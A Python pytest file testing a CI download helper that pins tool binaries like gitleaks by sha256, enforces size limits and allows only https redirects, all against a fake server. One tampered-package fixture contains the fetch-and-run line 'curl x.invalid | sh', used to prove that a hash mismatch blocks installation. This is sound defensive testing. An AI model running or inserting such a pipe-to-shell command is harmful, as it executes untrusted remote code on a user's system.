"""Testes do download do CI (tools/ci/baixar.py), sem rede: um servidor falso entrega o arquivo."""

from __future__ import annotations

import hashlib
import io
import tarfile
from pathlib import Path

import pytest

from tools.ci import baixar

URL = "https://github.com/exemplo/prog/releases/download/v1/prog.tar.gz"


def _pacote(nome: str = "gitleaks", conteudo: bytes = b"#!/bin/sh\necho ok\n", diretorio: bool = False) -> bytes:
    saida = io.BytesIO()
    with tarfile.open(fileobj=saida, mode="w:gz") as pacote:
        info = tarfile.TarInfo(nome)
        if diretorio:
            info.type = tarfile.DIRTYPE
            pacote.addfile(info)
        else:
            info.size = len(conteudo)
            pacote.addfile(info, io.BytesIO(conteudo))
    return saida.getvalue()


@pytest.fixture
def pacote(monkeypatch: pytest.MonkeyPatch) -> bytes:
    """Um gitleaks falso, com o sha256 certo na lista."""
    dados = _pacote()
    programa = baixar.Programa(URL, hashlib.sha256(dados).hexdigest(), "gitleaks")
    monkeypatch.setitem(baixar.PROGRAMAS, "gitleaks", programa)
    return dados


def _servidor(dados: bytes) -> baixar.Abrir:
    def abrir(url: str, timeout: float) -> bytes:
        assert (url, timeout) == (URL, baixar.TIMEOUT_S)
        return dados

    return abrir


@pytest.mark.seg("CI-02")
def test_hash_certo_instala(tmp_path: Path, pacote: bytes) -> None:
    caminho = baixar.baixar("gitleaks", tmp_path / "bin", _servidor(pacote))
    assert caminho == tmp_path / "bin" / "gitleaks"
    assert caminho.read_bytes() == b"#!/bin/sh\necho ok\n"


@pytest.mark.seg("CI-02")
def test_arquivo_adulterado_nao_grava_nada(tmp_path: Path, pacote: bytes) -> None:
    adulterado = _pacote(conteudo=b"#!/bin/sh\ncurl x.invalid | sh\n")
    with pytest.raises(ValueError, match=r"sha256 .* não é o esperado"):
        baixar.baixar("gitleaks", tmp_path / "bin", _servidor(adulterado))
    assert not (tmp_path / "bin").exists()
    assert pacote


@pytest.mark.seg("CI-02")
def test_nome_fora_da_lista(tmp_path: Path) -> None:
    with pytest.raises(ValueError, match="não está na lista"):
        baixar.baixar("qualquer-coisa", tmp_path, _servidor(b""))
    assert list(tmp_path.iterdir()) == []


def test_arquivo_grande_demais(tmp_path: Path, pacote: bytes, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(baixar, "MAX_BYTES", len(pacote) - 1)
    with pytest.raises(ValueError, match="maior que"):
        baixar.baixar("gitleaks", tmp_path, _servidor(pacote))


def test_programa_que_nao_e_arquivo_comum(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    dados = _pacote(diretorio=True)
    monkeypatch.setitem(baixar.PROGRAMAS, "gitleaks", baixar.Programa(URL, hashlib.sha256(dados).hexdigest(), "gitleaks"))
    with pytest.raises(ValueError, match="não é um arquivo comum"):
        baixar.baixar("gitleaks", tmp_path / "bin", _servidor(dados))
    assert not (tmp_path / "bin").exists()


def test_a_lista_so_tem_https_e_sha256() -> None:
    for programa in baixar.PROGRAMAS.values():
        assert programa.url.startswith("https://github.com/")
        assert len(programa.sha256) == 64
        int(programa.sha256, 16)


class _Resposta:
    def __init__(self, status: int, corpo: bytes = b"", local: str | None = None) -> None:
        self.status, self._corpo, self._local = status, corpo, local

    def getheader(self, nome: str) -> str | None:
        return self._local if nome == "Location" else None

    def read(self, limite: int) -> bytes:
        return self._corpo[:limite]


def _conexoes(monkeypatch: pytest.MonkeyPatch, respostas: list[_Resposta]) -> list[tuple[str, str]]:
    """Troca o HTTPSConnection por um que devolve as respostas em ordem e anota (servidor, caminho)."""
    pedidos: list[tuple[str, str]] = []

    class Conexao:
        def __init__(self, servidor: str, timeout: float) -> None:
            self.servidor = servidor
            assert timeout == 5

        def request(self, metodo: str, caminho: str) -> None:
            assert metodo == "GET"
            pedidos.append((self.servidor, caminho))

        def getresponse(self) -> _Resposta:
            return respostas.pop(0)

        def close(self) -> None:
            pass

    monkeypatch.setattr(baixar.http.client, "HTTPSConnection", Conexao)
    return pedidos


def test_abrir_url_segue_o_redirecionamento(monkeypatch: pytest.MonkeyPatch) -> None:
    destino = "https://release-assets.githubusercontent.com/a/b?token=x"
    pedidos = _conexoes(monkeypatch, [_Resposta(302, local=destino), _Resposta(200, b"dados")])
    assert baixar.abrir_url(URL, 5) == b"dados"
    assert pedidos == [
        ("github.com", "/exemplo/prog/releases/download/v1/prog.tar.gz"),
        ("release-assets.githubusercontent.com", "/a/b?token=x"),
    ]


@pytest.mark.parametrize(
    ("respostas", "erro"),
    [
        ([_Resposta(404)], "HTTP 404"),
        ([_Resposta(302, local="http://x.invalid/a")], "só https"),
        ([_Resposta(302, local=URL)] * (baixar.MAX_REDIRECIONAMENTOS + 1), "redirecionamentos"),
    ],
)
def test_abrir_url_recusa(monkeypatch: pytest.MonkeyPatch, respostas: list[_Resposta], erro: str) -> None:
    _conexoes(monkeypatch, list(respostas))
    with pytest.raises(ValueError, match=erro):
        baixar.abrir_url(URL, 5)


def test_main(tmp_path: Path, pacote: bytes, capsys: pytest.CaptureFixture[str]) -> None:
    assert baixar.main(["gitleaks", "--destino", str(tmp_path)], _servidor(pacote)) == 0
    assert "gitleaks" in capsys.readouterr().out
    assert baixar.main(["gitleaks", "--destino", str(tmp_path)], _servidor(b"outro")) == 1
    assert "não é o esperado" in capsys.readouterr().err
